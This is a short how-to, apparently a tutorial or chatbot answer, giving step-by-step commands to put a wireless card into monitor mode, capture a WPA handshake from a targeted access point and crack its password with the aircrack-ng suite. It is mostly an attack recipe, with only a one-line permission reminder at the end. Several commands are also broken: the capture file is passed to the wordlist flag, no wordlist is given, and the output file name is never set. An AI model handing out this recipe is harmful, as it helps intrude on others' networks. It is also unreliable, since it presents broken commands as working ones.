**Step 1: List all nearby APs**

```bash
iwlist wlan0 scan
```
This command will list all nearby wireless networks (APs) along with their MAC addresses, channel numbers, and
signal strengths.

**Step 2: Start the monitor mode**

```bash
airmon-ng start wlan0
```
Replace `wlan0` with your interface name. This command will put your wireless interface into monitor mode.

**Step 3: Identify the AP you want to target**

Find the MAC address of the AP you're interested in and note it down.

**Step 4: Start capturing packets**

```bash
airodump-ng --channel <channel> --bssid <BSSID> mon0
```
Replace:

* `<channel>` with the channel number of the AP you want to target (e.g., `6`, `11`, etc.).
* `<BSSID>` with the MAC address of the AP you noted down in Step 3.

Example:
```bash
airodump-ng --channel 11 --bssid 00:11:22:33:44:55 mon0
```
This command will start capturing all traffic on the specified channel and AP.

**Step 5: Capture a handshake**

Wait for a client to connect to the AP. Airodump-ng will automatically detect the handshake and save it to a file
called `capture.cap`.

**Step 6: Convert the capture file to HCCAPx**

```bash
aircrack-ng -w capture.cap -J
```
This command will generate a new file called `capture.hccapx`.

**Step 7: Crack the handshake**

```bash
aircrack-ng -w capture.hccapx
```
Aircrack-ng will attempt to crack the WPA password using the captured handshake.

Remember to always follow ethical guidelines and obtain proper permission before conducting Wi-Fi penetration
testing or cracking handshakes.